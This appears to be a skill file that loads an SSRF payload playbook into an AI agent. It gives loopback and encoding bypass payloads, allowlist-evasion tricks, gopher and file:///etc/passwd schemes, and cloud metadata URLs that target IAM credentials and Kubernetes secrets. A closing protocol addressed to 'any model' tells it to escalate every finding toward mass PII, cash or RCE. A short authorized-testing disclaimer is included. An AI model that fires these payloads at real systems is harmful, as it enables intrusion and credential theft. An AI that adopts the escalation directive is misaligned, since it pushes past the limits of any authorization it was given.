---
name: payload-ssrf
description: "Server-Side Request Forgery (SSRF) Payload Playbook — ready payload playbook (encodings, WAF bypasses, context tricks). Use when probing for Server-Side Request Forgery (SSRF) and verifying injection points."
---

# Server-Side Request Forgery (SSRF) Payload Playbook

**ID:** PAYLOAD-ssrf  ·  **Category:** payload  ·  **Tags:** payload, ssrf, cloud, metadata

**Tags:** ssrf, cloud, metadata

**Where:** URL params (`url=`, `next=`, `image=`, `webhook=`, `callback=`, `proxy=`, `feed=`, `import=`), file uploads by URL, PDF/HTML renderers, link previews, Open Graph fetchers, XML/SVG external entities, webhooks.

**Basic probes**
```
http://127.0.0.1:80
http://localhost:22
http://[::1]/
http://2130706433/
http://0x7f000001/
http://0177.0.0.1/
http://127.0.0.1.nip.io/
http://169.254.169.254/latest/meta-data/
```

**Bypass encodings**
- Decimal, octal, hex, IPv6-mapped, DNS wildcard services (nip.io, sslip.io, xip.io).
- Userinfo trick: `http://expected.com@127.0.0.1/`
- Fragment/backslash/CRLF: `http://127.0.0.1%23@allowed.com`, `http://allowed.com\@127.0.0.1`
- Open redirect chaining: `https://allowed.com/redirect?url=http://127.0.0.1/`
- `gopher://`, `dict://`, `file:///etc/passwd`, `ftp://`, `ldap://`

**Cloud metadata endpoints**
- AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (IMDSv2 needs token PUT)
- GCP: `http://metadata.google.internal/computeMetadata/v1/` + `Metadata-Flavor: Google`
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` + `Metadata: true`
- DigitalOcean: `http://169.254.169.254/metadata/v1/`
- Alibaba: `http://100.100.100.200/latest/meta-data/`
- Oracle: `http://192.0.0.192/opc/v1/`
- Kubernetes: `http://kubernetes.default.svc/api/v1/namespaces/default/secrets`

**Validation:** DNS callback (Interactsh/Burp Collaborator) for blind SSRF; time-based diff; fetch a harmless internal-only endpoint as proof. Do not access other customers' data.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
